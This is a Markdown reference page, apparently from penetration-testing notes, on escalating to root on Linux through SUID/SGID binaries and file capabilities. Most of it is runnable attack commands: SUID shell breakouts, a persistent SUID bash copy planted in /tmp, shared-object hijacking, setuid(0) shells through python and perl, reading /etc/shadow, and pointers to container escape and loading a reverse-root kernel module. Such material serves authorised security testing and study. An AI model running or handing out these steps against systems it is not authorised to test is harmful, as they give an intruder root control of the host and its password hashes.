---
title: SUID, SGID and capabilities
description: Find SUID/SGID binaries and file capabilities, then use GTFOBins breakouts, shared-object hijacks, and capability abuse.
status: unverified
origin: privilege-escalation/linux-privesc.md §4–5, §14
related:
  - linux-privilege-escalation/sudo
  - linux-privilege-escalation/containers
sources:
  - gtfobins
---

## SUID / SGID binaries

```bash
find / -perm -4000 -type f 2>/dev/null                 # SUID
find / -perm -2000 -type f 2>/dev/null                 # SGID
find / -perm -u=s -type f 2>/dev/null -exec ls -la {} \;
```
- Cross-reference each unusual binary against **GTFOBins** (`suid` function).
- Classic SUID breakouts:
```bash
./find . -exec /bin/sh -p \; -quit
bash -p                        # if /bin/bash itself is SUID
cp /bin/bash /tmp/bash; chmod +s /tmp/bash   # if you got root once
env /tmp/bash -p
# nmap, vim, less, more, nano, cp, mv, awk, python, perl, tar, zip, systemctl ... all have GTFOBins SUID paths
```
- Shared object hijack: `strace -v -f -e trace=file ./suidbin 2>&1 | grep -i -E "open|stat" | grep -i ENOENT`
  → if it loads a missing `.so` from a writable path, drop a malicious one.

## Capabilities

```bash
getcap -r / 2>/dev/null
```
- `cap_setuid+ep` on python/perl/ruby etc. = root:
```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
./perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/sh";'
```
- `cap_dac_read_search` → read any file (e.g. `/etc/shadow`).

### Capabilities quick wins

```bash
getcap -r / 2>/dev/null
# cap_setuid    -> setuid(0) then shell (python/perl/ruby above)
# cap_dac_read_search / cap_dac_override -> read any file (shadow) / write any file
# cap_sys_admin / cap_sys_ptrace -> container escape / inject into root process
# cap_sys_module -> load a kernel module (insmod a reverse-root module)
```
